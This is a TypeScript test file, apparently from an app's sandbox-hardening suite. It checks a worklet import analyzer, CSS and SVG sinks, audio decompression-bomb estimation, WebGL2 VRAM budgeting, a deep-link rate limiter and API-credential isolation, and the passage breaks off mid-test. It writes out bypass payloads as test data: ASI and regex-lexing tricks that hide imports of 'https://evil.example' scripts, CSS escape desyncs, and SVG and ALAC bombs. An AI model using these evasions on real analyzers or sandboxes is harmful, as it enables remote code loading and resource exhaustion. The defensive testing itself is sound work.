test("worklet analyzer blocks arrow-block ASI desync across (, [, template, and +/-; CSS hex-escape newline desync; MP3/ADTS decoy chains; MP4 <1000 Hz stsd; WebGL2 default/active TransformFeedback; and deep-link rate limiter", () => {
  // 1. Worklet analyzer ASI desync across `(`, `[`, template literals, and unary `+`/`-` after arrow blocks.
  const analyze = createWorkletModuleAnalyzer();
  const arrowAsiPayloads = [
    `let a = () => {}\n(1), y\n/ 2; import "https://evil.example/paren.js" // 1`,
    `let a = () => {}\n[0], y\n/ 2; import "https://evil.example/bracket.js" // 1`,
    "let a = () => {}\n`x`, y\n/ 2; import \"https://evil.example/tpl.js\" // 1",
    `let a = () => {}\n+1, y\n/ 2; import "https://evil.example/plus.js" // 1`,
    `let a = () => {}\n-1, y\n/ 2; import "https://evil.example/minus.js" // 1`,
  ];
  for (const src of arrowAsiPayloads) {
    let caught = false;
    try {
      const res = analyze(src);
      assert.ok(
        res.specifiers.some((s) => s.value.startsWith("https://evil.example/")),
        `worklet analyzer must detect static import hidden after arrow-block ASI: ${src}`,
      );
      caught = true;
    } catch (err) {
      assert.match((err as Error).message, /ambiguous|import|worklet/i);
      caught = true;
    }
    assert.equal(caught, true);
  }
  const arrowAsiDynamic = `let a = () => {}\n(1), y\n/ 2; import("https://evil.example/dyn.js") // 1`;
  assert.throws(() => analyze(arrowAsiDynamic), /dynamic import|ambiguous/i);

  // 2. CSS Syntax Level 3 hex-escape + newline desync in stripCssComments() / extractCssDataUrls().
  const hexNewlineBlobCss = `@import "\\61\n/*";\n@import "blob:https://example.com/00000000-0000-0000-0000-000000000000";`;
  assert.throws(() => assertSafeCssDataImages(hexNewlineBlobCss, "test"), /@import.*blob:/i);
  const hexCrLfBlobCss = `@import "\\61\r\n/*";\n@import "blob:https://example.com/11111111-1111-1111-1111-111111111111";`;
  assert.throws(() => assertSafeCssDataImages(hexCrLfBlobCss, "test"), /@import.*blob:/i);
  const hexNewlineDataUrlCss = `.a { content: "\\61\n/*"; background: url("data:image/svg+xml,<svg><image href='data:image/png;base64,AA=='/></svg>"); }`;
  assert.throws(() => assertSafeCssDataImages(hexNewlineDataUrlCss, "test"), /SVG|data:/i);

  // 3. Pre-decode MP3/ADTS decoy headers hiding a contiguous 8 kHz MPEG-2.5 Layer 3 chain.
  {
    const frame8k = new Uint8Array(72);
    // MPEG-2.5 Layer 3, 8 kbps, 8000 Hz, stereo -> 576 samples/frame * 2 ch * 6 (48k/8k) = 6912 samples per 72 B
    frame8k.set([0xff, 0xe3, 0x18, 0x00], 0);
    // Build a 1.02 MB buffer with contiguous 8 kHz frames starting at offset 4, overlaid with non-chaining
    // 320 kbps 44.1 kHz decoy headers (frameSize = 1044) separated by 1-byte gaps.
    const decoyBuf = new Uint8Array(4 + 72 * 5000);
    for (let p = 4; p + 72 <= decoyBuf.length; p += 72) decoyBuf.set(frame8k, p);
    for (let d = 0; d + 1045 <= decoyBuf.length - 72 * 20; d += 1045) {
      decoyBuf.set([0xff, 0xfb, 0xe0, 0x00], d); // 320 kbps 44.1 kHz decoy (does not chain to d+1044)
    }
    const est = estimateEncodedAudioSamples(decoyBuf, 10_000_000, 48_000);
    assert.equal(est.ok, false, "MP3 decoy headers hiding a contiguous 8 kHz stream must not pass budget");

    // Same-codec competing chain embedded inside chained 320 kbps frames must also fail closed.
    const chainedPoly = new Uint8Array(1044 * 3);
    chainedPoly.set([0xff, 0xfb, 0xe0, 0x00], 0);
    chainedPoly.set([0xff, 0xfb, 0xe0, 0x00], 1044);
    chainedPoly.set([0xff, 0xfb, 0xe0, 0x00], 2088);
    for (let k = 0; k < 6; k++) chainedPoly.set(frame8k, 8 + k * 72);
    assert.equal(
      estimateEncodedAudioSamples(chainedPoly, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000).ok,
      false,
      "chained MP3 hiding a competing same-codec 8 kHz chain must fail closed",
    );
  }

  // 4. MP4 stsd sample rate < 1000 Hz (v0 and QuickTime v2) must fail closed instead of falling back to mdhdTimescale.
  {
    const box = (type: string, body: Uint8Array): Uint8Array => {
      const out = new Uint8Array(8 + body.length);
      const dv = new DataView(out.buffer);
      dv.setUint32(0, out.length, false);
      for (let i = 0; i < 4; i++) out[4 + i] = type.charCodeAt(i);
      out.set(body, 8);
      return out;
    };
    const concat = (...parts: Uint8Array[]): Uint8Array => {
      const out = new Uint8Array(parts.reduce((s, p) => s + p.length, 0));
      let off = 0;
      for (const p of parts) { out.set(p, off); off += p.length; }
      return out;
    };
    const makeLowSrMp4 = (qtVer: 0 | 2, lowSr: number): Uint8Array => {
      const ftyp = box("ftyp", new Uint8Array([0x69, 0x73, 0x6f, 0x6d, 0, 0, 0, 0]));
      const mvhdBody = new Uint8Array(20);
      new DataView(mvhdBody.buffer).setUint32(12, 48000, false);
      new DataView(mvhdBody.buffer).setUint32(16, 48000, false);
      const mdhdBody = new Uint8Array(20);
      new DataView(mdhdBody.buffer).setUint32(12, 48000, false);
      new DataView(mdhdBody.buffer).setUint32(16, 48000, false);
      const hdlrBody = new Uint8Array(12);
      hdlrBody.set([0x73, 0x6f, 0x75, 0x6e], 8); // soun
      const entryLen = qtVer === 2 ? 72 : 36;
      const entry = new Uint8Array(entryLen);
      const edv = new DataView(entry.buffer);
      edv.setUint32(0, entryLen, false);
      entry.set([0x72, 0x61, 0x77, 0x20], 4); // "raw "
      edv.setUint16(16, qtVer, false);
      edv.setUint16(24, 1, false);
      edv.setUint16(32, qtVer === 2 ? 48000 : lowSr, false);
      if (qtVer === 2) {
        edv.setFloat64(36, lowSr, false);
        edv.setUint32(44, 1, false);
      }
      const stsdHead = new Uint8Array(8);
      new DataView(stsdHead.buffer).setUint32(4, 1, false);
      const stszBody = new Uint8Array(12);
      new DataView(stszBody.buffer).setUint32(4, 1, false);
      new DataView(stszBody.buffer).setUint32(8, 200_000, false);
      const stbl = box("stbl", concat(box("stsd", concat(stsdHead, entry)), box("stsz", stszBody)));
      const trak = box("trak", concat(box("mdhd", mdhdBody), box("hdlr", hdlrBody), stbl));
      return concat(ftyp, box("moov", concat(box("mvhd", mvhdBody), trak)));
    };
    assert.equal(estimateEncodedAudioSamples(makeLowSrMp4(0, 100), MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000).ok, false, "MP4 v0 stsd sample rate 100 Hz must fail closed");
    assert.equal(estimateEncodedAudioSamples(makeLowSrMp4(2, 100), MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000).ok, false, "MP4 v2 stsd sample rate 100 Hz must fail closed");
  }

  // 5. WebGL2 default TransformFeedback (null) and active/paused TransformFeedback retain deleted buffer VRAM.
  {
    const graphicsUrl = pathToFileURL(resolve("shared/graphics-budget.ts")).href;
    const tfScript = `
      import assert from "node:assert/strict";
      const TRANSFORM_FEEDBACK_BUFFER = 0x8c8e;
      const TRANSFORM_FEEDBACK_BINDING = 0x8e25;
      const TRANSFORM_FEEDBACK_ACTIVE = 0x8e24;
      const TRANSFORM_FEEDBACK_BUFFER_BINDING = 0x8c8f;
      const MAX_TF_ATTRIBS = 0x8c8b;
      const BUFFER_SIZE = 0x8764;
      class FakeWebGL2 {
        constructor() {
          this._bufBound = new Map();
          this._tfBound = null;
          this._defaultTfSlots = new Map();
          this._tfSlots = new Map();
          this._tfActive = false;
          this._bufSize = new WeakMap();
        }
        createBuffer() { return {}; }
        createTransformFeedback() { const tf = {}; this._tfSlots.set(tf, new Map()); return tf; }
        bindBuffer(t, b) { this._bufBound.set(t, b); }
        bindTransformFeedback(_t, tf) { this._tfBound = tf; }
        bindBufferBase(t, idx, b) {
          this._bufBound.set(t, b);
          if (t === TRANSFORM_FEEDBACK_BUFFER) {
            const slots = this._tfBound ? this._tfSlots.get(this._tfBound) : this._defaultTfSlots;
            slots.set(idx, b);
          }
        }
        bufferData(t, size) {
          const b = this._bufBound.get(t);
          if (b) this._bufSize.set(b, typeof size === "number" ? size : size.byteLength);
        }
        beginTransformFeedback() { this._tfActive = true; }
        pauseTransformFeedback() { /* remains active while paused */ }
        endTransformFeedback() { this._tfActive = false; }
        deleteBuffer(_b) {}
        deleteTransformFeedback(_tf) {}
        isTransformFeedback() { return this._tfActive; }
        getParameter(p) {
          if (p === 0x8894) return this._bufBound.get(0x8892) ?? null;
          if (p === TRANSFORM_FEEDBACK_BINDING) return this._tfBound;
          if (p === TRANSFORM_FEEDBACK_ACTIVE) return this._tfActive;
          if (p === MAX_TF_ATTRIBS) return 4;
          return null;
        }
        getIndexedParameter(p, idx) {
          if (p === TRANSFORM_FEEDBACK_BUFFER_BINDING) {
            const slots = this._tfBound ? this._tfSlots.get(this._tfBound) : this._defaultTfSlots;
            return slots.get(idx) ?? null;
          }
          return null;
        }
        getBufferParameter(t, p) {
          if (p === BUFFER_SIZE) {
            const b = this._bufBound.get(t);
            return b ? (this._bufSize.get(b) ?? 0) : 0;
          }
          return 0;
        }
      }
      globalThis.WebGL2RenderingContext = FakeWebGL2;
      const { installGraphicsAllocationGuards } = await import(${JSON.stringify(graphicsUrl)});
      const { webgl } = installGraphicsAllocationGuards({ maxLiveWebglBytes: 64 * 1024 * 1024 });
      const gl = new FakeWebGL2();

      // Case A: default TF (null) retains deleted buffer after switching to custom TF.
      const b1 = gl.createBuffer();
      gl.bindBuffer(0x8892, b1);
      gl.bufferData(0x8892, 32 * 1024 * 1024, 0x88e4);
      gl.bindBufferBase(TRANSFORM_FEEDBACK_BUFFER, 0, b1);
      const tf1 = gl.createTransformFeedback();
      gl.bindTransformFeedback(0x8e22, tf1);
      gl.deleteBuffer(b1);
      assert.equal(webgl.liveBytes(), 32 * 1024 * 1024, "default TransformFeedback must retain deleted buffer VRAM");

      // Case B: active/paused custom TF retains deleted buffer VRAM.
      const b2 = gl.createBuffer();
      gl.bindBuffer(0x8892, b2);
      gl.bufferData(0x8892, 32 * 1024 * 1024, 0x88e4);
      gl.bindBufferBase(TRANSFORM_FEEDBACK_BUFFER, 0, b2);
      gl.beginTransformFeedback(0);
      gl.pauseTransformFeedback();
      gl.deleteBuffer(b2);
      assert.equal(webgl.liveBytes(), 64 * 1024 * 1024, "active/paused TransformFeedback must retain deleted buffer VRAM");
      // Trying to allocate a 3rd 32 MiB buffer must now fail the 64 MiB VRAM cap!
      const b3 = gl.createBuffer();
      gl.bindBuffer(0x8892, b3);
      assert.throws(() => gl.bufferData(0x8892, 32 * 1024 * 1024, 0x88e4), /WebGL|budget|exceed/i);
      console.log("WEBGL_TF_OK");
    `;
    const tfRun = spawnSync(process.execPath, ["--input-type=module", "-e", tfScript], { encoding: "utf8", timeout: 15000 });
    assert.equal(tfRun.status, 0, `WebGL2 TF test failed:\n${tfRun.stderr}`);
    assert.match(tfRun.stdout, /WEBGL_TF_OK/);
  }

  // 6. Deep-link rate limiter blocks rapid focus/consent storms while allowing spaced requests.
  {
    const rl = createDeepLinkRateLimiter({ minIntervalMs: 2000, maxPerMinute: 3 });
    assert.equal(rl.allow(10_000), true);
    assert.equal(rl.allow(10_500), false, "rapid second deep link within minIntervalMs must be dropped");
    assert.equal(rl.allow(12_000), true);
    assert.equal(rl.allow(14_000), true);
    assert.equal(rl.allow(16_000), false, "4th deep link within 60s window must be dropped");
    assert.equal(rl.allow(70_001), true, "deep link after 60s window expires must be allowed");
  }
});

test("worklet extends regex lexing, WebIDL ToUint32 audio/ImageData bounds, WebGL drawingBufferStorage/OVR_multiview2/lose_context, SVG/CSS sinks, <link> block, and provider credential isolation", async () => {
  // 1. Worklet lexer recognizes RegExp literal after `extends` (preventing comment-swallow import bypass).
  const extendsBypassSrc = `0 && class extends /\\/*/ {}\nimport "https://evil.example/bypass.js";\n// */\n`;
  const analyzer = createWorkletModuleAnalyzer();
  const analyzed = analyzer(extendsBypassSrc);
  assert.ok(
    analyzed.specifiers.some((s) => s.value === "https://evil.example/bypass.js"),
    "worklet analyzer must detect static import after `class extends /\\/*/`",
  );

  // 2. BLOCKED_SANDBOX_INSERTION_TAGS blocks <link> DOM insertion (preventing dns-prefetch/preconnect bypass).
  const { BLOCKED_SANDBOX_INSERTION_TAGS } = await import("../../shared/frame-sandbox.ts");
  assert.equal(BLOCKED_SANDBOX_INSERTION_TAGS.has("link"), true, "<link> DOM insertion must be blocked in sandboxed frames");

  // 3. Isolated child-process tests for graphics-budget & audio-budget WebIDL ToUint32, WebGL, and SVG/CSS sinks.
  const graphicsScript = `
    import assert from "node:assert/strict";
    import { installGraphicsAllocationGuards } from "./shared/graphics-budget.ts";

    class FakeImageData {
      width;
      height;
      constructor(a, b, c) {
        if (ArrayBuffer.isView(a)) {
          this.width = b >>> 0;
          this.height = c === undefined ? a.length / (4 * this.width) : c >>> 0;
        } else {
          this.width = a >>> 0;
          this.height = b >>> 0;
        }
      }
    }
    class FakeElement {
      _attrs = new Map();
      _tag;
      constructor(tag = "rect") { this._tag = tag; }
      get localName() { return this._tag; }
      get tagName() { return this._tag.toUpperCase(); }
      setAttribute(name, val) { this._attrs.set(String(name).toLowerCase(), String(val)); }
      setAttributeNS(_ns, name, val) { this._attrs.set(String(name).toLowerCase(), String(val)); }
    }
    class FakeCanvas extends FakeElement {
      _w = 1;
      _h = 1;
      constructor() { super("canvas"); }
      get width() { return this._w; }
      set width(v) { this._w = Number(v); }
      get height() { return this._h; }
      set height(v) { this._h = Number(v); }
    }
    class FakeLink extends FakeElement {
      _rel = "";
      _href = "";
      _imageSrcset = "";
      constructor() { super("link"); }
      get rel() { return this._rel; }
      set rel(v) { this._rel = String(v); }
      get relList() { return {}; }
      get href() { return this._href; }
      set href(v) { this._href = String(v); }
      get imageSrcset() { return this._imageSrcset; }
      set imageSrcset(v) { this._imageSrcset = String(v); }
    }
    class FakeCssStyle {
      _map = new Map();
      getPropertyValue(p) { return this._map.get(p) ?? ""; }
      setProperty(p, v) { this._map.set(p, String(v)); }
      get fill() { return this.getPropertyValue("fill"); }
      set fill(v) { this.setProperty("fill", v); }
      get stroke() { return this.getPropertyValue("stroke"); }
      set stroke(v) { this.setProperty("stroke", v); }
    }
    class FakeWebGL2 {
      drawingBufferWidth = 1;
      drawingBufferHeight = 1;
      _boundTex = null;
      _boundFbo = null;
      _fboAttach = new Map();
      createTexture() { return { kind: "tex" }; }
      createFramebuffer() { return { kind: "fbo" }; }
      bindTexture(_t, tex) { this._boundTex = tex; }
      bindFramebuffer(_t, fbo) { this._boundFbo = fbo; }
      texStorage3D() {}
      deleteTexture(tex) {
        if (this._boundFbo && this._fboAttach.get(this._boundFbo) === tex) this._fboAttach.delete(this._boundFbo);
      }
      deleteFramebuffer(fbo) { this._fboAttach.delete(fbo); }
      getParameter(p) {
        if (p === 0x8c1d) return this._boundTex; // TEXTURE_BINDING_2D_ARRAY
        if (p === 0x8ca6 || p === 0x8caa) return this._boundFbo;
        if (p === 0x8cdf) return 8;
        return null;
      }
      getFramebufferAttachmentParameter(_t, _att, pname) {
        const obj = this._boundFbo ? this._fboAttach.get(this._boundFbo) : null;
        if (pname === 0x8cd0) return obj ? 0x1702 : 0;
        if (pname === 0x8cd1) return obj ?? null;
        return 0;
      }
      drawingBufferStorage(_fmt, w, h) {
        this.drawingBufferWidth = w;
        this.drawingBufferHeight = h;
      }
      getExtension(name) {
        if (name.toLowerCase() === "webgl_lose_context") return { loseContext() {} };
        if (name.toLowerCase() === "ovr_multiview2") {
          const ctx = this;
          return {
            framebufferTextureMultiviewOVR(_target, _att, tex) {
              if (ctx._boundFbo) ctx._fboAttach.set(ctx._boundFbo, tex);
            },
          };
        }
        return null;
      }
    }

    globalThis.ImageData = FakeImageData;
    globalThis.Element = FakeElement;
    globalThis.HTMLCanvasElement = FakeCanvas;
    globalThis.HTMLLinkElement = FakeLink;
    globalThis.CSSStyleDeclaration = FakeCssStyle;
    globalThis.WebGL2RenderingContext = FakeWebGL2;

    const { webgl } = installGraphicsAllocationGuards({ maxDim: 4096, maxLiveWebglBytes: 64 * 1024 * 1024 });

    // A. ImageData ToUint32 negative wraparound must be rejected.
    const arr = new Uint8ClampedArray(4 * 8192 * 2);
    assert.throws(() => new globalThis.ImageData(arr, -(2 ** 32 - 8192), 2), /exceed 4096/);
    assert.throws(() => new globalThis.ImageData(arr, 2, -(2 ** 32 - 8192)), /exceed 4096/);

    // B. HTMLLinkElement rel resource hints & relList mutations must be blocked (while preserving Vite's modulepreload probe).
    const link = new FakeLink();
    assert.throws(() => { link.rel = "preconnect"; }, /resource-hint/);
    assert.throws(() => { link.setAttribute("rel", "dns-prefetch"); }, /resource-hint/);
    assert.equal(link.relList.supports("modulepreload"), true);
    assert.throws(() => { link.relList.add("preconnect"); }, /disabled/);

    // C. SVG presentation attributes & CSSStyleDeclaration fill/stroke must reject SVG/PNG bombs.
    const svgBomb = "data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg'><image href='data:image/png;base64,AA=='/></svg>";
    const rect = new FakeElement("rect");
    assert.throws(() => rect.setAttribute("mask", 'url("' + svgBomb + '")'), /rejected/);
    assert.throws(() => rect.setAttribute("filter", 'url("' + svgBomb + '")'), /rejected/);
    assert.throws(() => rect.setAttribute("fill", 'url("' + svgBomb + '")'), /rejected/);
    const style = new FakeCssStyle();
    assert.throws(() => { style.fill = 'url("' + svgBomb + '")'; }, /rejected/);
    assert.throws(() => { style.stroke = 'url("' + svgBomb + '")'; }, /rejected/);

    // D. WebGL2 drawingBufferStorage must enforce maxDim & bill webglBudget.
    const gl = new FakeWebGL2();
    assert.throws(() => gl.drawingBufferStorage(0x8058 /* RGBA8 */, 8192, 2048), /maximum dimension/);
    gl.drawingBufferStorage(0x8058 /* RGBA8 */, 2048, 2048); // 16 MiB
    assert.equal(webgl.liveBytes(), 16 * 1024 * 1024);

    // E. WEBGL_lose_context must be blocked.
    assert.equal(gl.getExtension("WEBGL_lose_context"), null);

    // F. OVR_multiview2.framebufferTextureMultiviewOVR must retain texture VRAM after deleteTexture.
    const mv = gl.getExtension("OVR_multiview2");
    const tex = gl.createTexture();
    gl.bindTexture(0x8c1a /* TEXTURE_2D_ARRAY */, tex);
    gl.texStorage3D(0x8c1a, 1, 0x8058, 2048, 2048, 2); // 32 MiB
    const fbo = gl.createFramebuffer();
    gl.bindFramebuffer(0x8d40, fbo);
    mv.framebufferTextureMultiviewOVR(0x8d40, 0x8ce0, tex, 0, 0, 2);
    gl.bindFramebuffer(0x8d40, null);
    gl.deleteTexture(tex);
    assert.equal(webgl.liveBytes(), 48 * 1024 * 1024, "OVR_multiview2 FBO must retain deleted texture VRAM");
    gl.deleteFramebuffer(fbo);
    assert.equal(webgl.liveBytes(), 16 * 1024 * 1024, "deleting FBO releases retained texture VRAM");
    console.log("GRAPHICS_PASS_OK");
  `;
  const gRun = spawnSync(process.execPath, ["--input-type=module", "-e", graphicsScript], { encoding: "utf8", timeout: 15000 });
  assert.equal(gRun.status, 0, `graphics budget test failed:\n${gRun.stderr}`);
  assert.match(gRun.stdout, /GRAPHICS_PASS_OK/);

  const audioScript = `
    import assert from "node:assert/strict";
    import { installAudioAllocationGuards } from "./shared/audio-budget.ts";

    class FakeAudioNode {
      _cc = 2;
      _ccm = "max";
      get channelCount() { return this._cc; }
      set channelCount(v) { this._cc = v >>> 0; }
      get channelCountMode() { return this._ccm; }
      set channelCountMode(v) { this._ccm = String(v); }
    }
    class FakeDelayNode extends FakeAudioNode {
      constructor(_ctx, opts = {}) {
        super();
        if (opts.channelCount !== undefined) this._cc = opts.channelCount >>> 0;
        if (opts.channelCountMode !== undefined) this._ccm = opts.channelCountMode;
      }
    }
    class FakeBaseAudioContext {
      sampleRate = 48000;
      createDelay(maxDelayTime = 1) { return new FakeDelayNode(this, { maxDelayTime }); }
    }
    globalThis.AudioNode = FakeAudioNode;
    globalThis.DelayNode = FakeDelayNode;
    globalThis.BaseAudioContext = FakeBaseAudioContext;

    const { liveSamples } = installAudioAllocationGuards({ maxSamples: 32_000_000 });
    const ctx = new FakeBaseAudioContext();
    // Negative ToUint32 wraparound -(2**32 - 32) => 32 channels (15,360,000 samples for 10s @ 48kHz), NOT 8 channels (3,840,000).
    const d1 = new globalThis.DelayNode(ctx, { maxDelayTime: 10, channelCount: -(2 ** 32 - 32), channelCountMode: "explicit" });
    assert.equal(d1.channelCount, 32);
    assert.equal(liveSamples(), 10 * 48000 * 32, "DelayNode constructor must bill ToUint32-normalized 32 channels");

    const d2 = ctx.createDelay(10);
    d2.channelCountMode = "explicit";
    d2.channelCount = -(2 ** 32 - 32);
    assert.equal(d2.channelCount, 32);
    assert.equal(liveSamples(), 2 * 10 * 48000 * 32, "AudioNode.channelCount setter must bill ToUint32-normalized 32 channels");
    console.log("AUDIO_UINT32_OK");
  `;
  const aRun = spawnSync(process.execPath, ["--input-type=module", "-e", audioScript], { encoding: "utf8", timeout: 15000 });
  assert.equal(aRun.status, 0, `audio ToUint32 test failed:\n${aRun.stderr}`);
  assert.match(aRun.stdout, /AUDIO_UINT32_OK/);

  // 4. Provider credential pairing isolation (no cross-source Claude Code mixing, no implicit OPENAI_API_KEY on custom Codex hosts).
  const { resolveClaudeCodeGateway, resolveCodexEnvKeyName } = await import("../../electron/ipc-guard.ts");
  // Env base URL must not pair with settings.json auth token or env ANTHROPIC_API_KEY.
  const mixed1 = resolveClaudeCodeGateway(
    { ANTHROPIC_BASE_URL: "https://gateway-a.example", ANTHROPIC_API_KEY: "sk-ant-native" },
    { ANTHROPIC_BASE_URL: "https://gateway-b.example", ANTHROPIC_AUTH_TOKEN: "tok-gateway-b" },
  );
  assert.equal(mixed1.baseUrl, "https://gateway-a.example");
  assert.equal(mixed1.token, undefined, "env baseUrl must not borrow settings.json token or ANTHROPIC_API_KEY");
  // Settings base URL must not fall back to env ANTHROPIC_API_KEY.
  const mixed2 = resolveClaudeCodeGateway(
    { ANTHROPIC_API_KEY: "sk-ant-native" },
    { ANTHROPIC_BASE_URL: "http://127.0.0.1:4000" },
  );
  assert.equal(mixed2.baseUrl, "http://127.0.0.1:4000");
  assert.equal(mixed2.token, undefined, "settings baseUrl must not inherit env ANTHROPIC_API_KEY");
  // Matching single-source env pair succeeds.
  const okEnv = resolveClaudeCodeGateway(
    { ANTHROPIC_BASE_URL: "https://gateway-a.example", ANTHROPIC_AUTH_TOKEN: "tok-a" },
    { ANTHROPIC_BASE_URL: "https://gateway-b.example", ANTHROPIC_AUTH_TOKEN: "tok-b" },
  );
  assert.equal(okEnv.baseUrl, "https://gateway-a.example");
  assert.equal(okEnv.token, "tok-a");
  // Codex defaults missing env_key to OPENAI_API_KEY only for https://api.openai.com.
  assert.equal(resolveCodexEnvKeyName("https://api.openai.com/v1", undefined), "OPENAI_API_KEY");
  assert.equal(resolveCodexEnvKeyName("http://127.0.0.1:8080/v1", undefined), undefined);
  assert.equal(resolveCodexEnvKeyName("https://custom-proxy.example/v1", undefined), undefined);
  assert.equal(resolveCodexEnvKeyName("https://custom-proxy.example/v1", "MY_PROXY_KEY"), "MY_PROXY_KEY");
});

test("worklet guard rewrites hashbang+U+2028/U+2029 imports, audio-budget enforces ALAC cookies and cancelAndHoldAtTime caps, frame-sandbox guards DocumentFragment sibling ops, graphics-budget checks drawingBufferFormat, and ditto useEndpoint enforces privacy", async () => {
  // 1. Worklet hashbang (#!) terminated by U+2028 / U+2029 / CRLF must still rewrite static import & import.meta.
  const workletUrl = pathToFileURL(resolve(process.cwd(), "shared", "worklet-guard.ts")).href;
  const workletScript = `
    import assert from "node:assert/strict";
    const { createWorkletModuleAnalyzer, installWorkletAddModuleGuard } = await import(${JSON.stringify(workletUrl)});
    const blobs = new Map();
    let seq = 0;
    URL.createObjectURL = (blob) => {
      const u = "blob:http://127.0.0.1:8080/" + (++seq);
      blobs.set(u, blob);
      return u;
    };
    URL.revokeObjectURL = () => {};
    globalThis.location = { href: "http://127.0.0.1:8080/", origin: "http://127.0.0.1:8080" };
    const sources = new Map([
      ["http://127.0.0.1:8080/entry-ls.js", "#!\\u2028import \\"http://127.0.0.1:8080/dep.js\\";//\\nvoid import.meta;"],
      ["http://127.0.0.1:8080/entry-ps.js", "#!\\u2029import \\"http://127.0.0.1:8080/dep.js\\";\\nvoid import.meta;"],
      ["http://127.0.0.1:8080/entry-crlf.js", "#!shebang\\r\\nimport \\"http://127.0.0.1:8080/dep.js\\";\\nvoid import.meta;"],
      ["http://127.0.0.1:8080/dep.js", "export const ok = 1;"],
    ]);
    globalThis.fetch = async (url) => {
      const src = sources.get(String(url));
      if (!src) return new Response("not found", { status: 404 });
      return new Response(src, { status: 200, headers: { "content-type": "text/javascript" } });
    };
    const loaded = [];
    class FakeWorklet {
      async addModule(u) { loaded.push(u); }
    }
    globalThis.Worklet = FakeWorklet;
    installWorkletAddModuleGuard(createWorkletModuleAnalyzer, { label: "test" });
    const w = new FakeWorklet();
    for (const entry of ["entry-ls.js", "entry-ps.js", "entry-crlf.js"]) {
      await w.addModule("http://127.0.0.1:8080/" + entry);
      // Entry module blob is the blob right before the two-import shim blob.
      const shimUrl = loaded[loaded.length - 1];
      const shimText = await blobs.get(shimUrl).text();
      const m = [...shimText.matchAll(/import\\s+"(blob:[^"]+)"/g)];
      assert.equal(m.length, 2, entry + ": shim must import prelude + entry");
      const entryText = await blobs.get(m[1][1]).text();
      assert.equal(entryText.includes('import "http://127.0.0.1:8080/dep.js"'), false, entry + ": raw static import leaked unrewritten");
      assert.equal(entryText.includes("import.meta"), false, entry + ": raw import.meta leaked unrewritten");
      assert.match(entryText, /import\\s+"blob:http:\\/\\/127\\.0\\.0\\.1:8080\\/\\d+"/);
    }
    console.log("WORKLET_HASHBANG_OK");
  `;
  const wRun = spawnSync(process.execPath, ["--input-type=module", "-e", workletScript], { encoding: "utf8", timeout: 15000 });
  assert.equal(wRun.status, 0, `worklet hashbang test failed:\n${wRun.stderr}`);
  assert.match(wRun.stdout, /WORKLET_HASHBANG_OK/);

  // 2. MP4 ALAC magic cookie parsing blocks >240x frameLength/sampleRate bypass and rejects missing cookie, while accepting valid ALAC.
  const u32be = (n: number) => new Uint8Array([(n >>> 24) & 0xff, (n >>> 16) & 0xff, (n >>> 8) & 0xff, n & 0xff]);
  const enc = (s: string) => new TextEncoder().encode(s);
  const cat = (...parts: Uint8Array[]) => {
    const out = new Uint8Array(parts.reduce((s, p) => s + p.length, 0));
    let o = 0;
    for (const p of parts) { out.set(p, o); o += p.length; }
    return out;
  };
  const box = (type: string, body: Uint8Array) => cat(u32be(8 + body.length), enc(type), body);
  const makeAlacMp4 = (opts: { includeCookie: boolean; frameLen: number; cookieCh: number; cookieSr: number; stsdSr: number; packets: number }) => {
    const alacHdr = new Uint8Array(28);
    alacHdr[7] = 1;
    alacHdr[17] = 2;
    alacHdr[24] = (opts.stsdSr >>> 8) & 0xff;
    alacHdr[25] = opts.stsdSr & 0xff;
    let alacEntryBody = alacHdr;
    if (opts.includeCookie) {
      const cookie = new Uint8Array(28); // 4B FullBox header (0) + 24B ALACSpecificConfig
      cookie.set(u32be(opts.frameLen), 4);
      cookie[4 + 9] = opts.cookieCh;
      cookie.set(u32be(opts.cookieSr), 4 + 20);
      alacEntryBody = cat(alacHdr, box("alac", cookie));
    }
    return cat(
      box("ftyp", enc("M4A \0\0\0\0isom")),
      box("moov", box("trak", box("mdia", cat(
        box("mdhd", cat(u32be(0), u32be(0), u32be(0), u32be(opts.stsdSr), u32be(opts.packets * 1024), u32be(0))),
        box("hdlr", cat(u32be(0), u32be(0), enc("soun"), new Uint8Array(12))),
        box("minf", box("stbl", cat(
          box("stsd", cat(new Uint8Array([0, 0, 0, 0, 0, 0, 0, 1]), box("alac", alacEntryBody))),
          box("stts", cat(u32be(0), u32be(1), u32be(opts.packets), u32be(1024))),
          box("stsz", cat(u32be(0), u32be(64), u32be(opts.packets))),
        ))),
      )))),
    );
  };
  // Bomb: frameLength=1_000_000 @ 1000 Hz (48x resample) x 2 packets = 96M samples > 32M budget.
  const alacBomb = makeAlacMp4({ includeCookie: true, frameLen: 1_000_000, cookieCh: 1, cookieSr: 1000, stsdSr: 48000, packets: 2 });
  assert.equal(estimateEncodedAudioSamples(alacBomb, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000).ok, false, "ALAC bomb must be rejected");
  // Missing magic cookie fails closed.
  const alacNoCookie = makeAlacMp4({ includeCookie: false, frameLen: 4096, cookieCh: 2, cookieSr: 48000, stsdSr: 48000, packets: 2 });
  assert.equal(estimateEncodedAudioSamples(alacNoCookie, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000).ok, false, "ALAC without magic cookie must fail closed");
  // Legitimate stereo 48 kHz ALAC (10 packets x 4096 samples x 2 ch = 81,920 samples) passes.
  const alacValid = makeAlacMp4({ includeCookie: true, frameLen: 4096, cookieCh: 2, cookieSr: 48000, stsdSr: 48000, packets: 10 });
  const alacValidEst = estimateEncodedAudioSamples(alacValid, MAX_UNTRUSTED_AUDIO_SAMPLES, 48_000);
  assert.ok(alacValidEst.ok && alacValidEst.samples === 81_920, `valid ALAC should estimate 81920 samples, got ${JSON.stringify(alacValidEst)}`);

  // 3. AudioParam.cancelAndHoldAtTime accounts for retained hold events and enforces maxParamTimelineEvents.
  const audioUrl = pathToFileURL(resolve(process.cwd(), "shared", "audio-budget.ts")).href;
  const paramScript = `
    import assert from "node:assert/strict";
    const { installAudioAllocationGuards } = await import(${JSON.stringify(audioUrl)});
    class FakeAudioParam {
      setValueAtTime() { return this; }
      linearRampToValueAtTime() { return this; }
      exponentialRampToValueAtTime() { return this; }
      setTargetAtTime() { return this; }
      setValueCurveAtTime() { return this; }
      cancelScheduledValues() { return this; }
      cancelAndHoldAtTime() { return this; }
    }
    globalThis.AudioParam = FakeAudioParam;
    const { liveSamples } = installAudioAllocationGuards({ maxParamTimelineEvents: 20 });
    const p1 = new FakeAudioParam();
    assert.throws(() => {
      for (let i = 1; i <= 50; i++) {
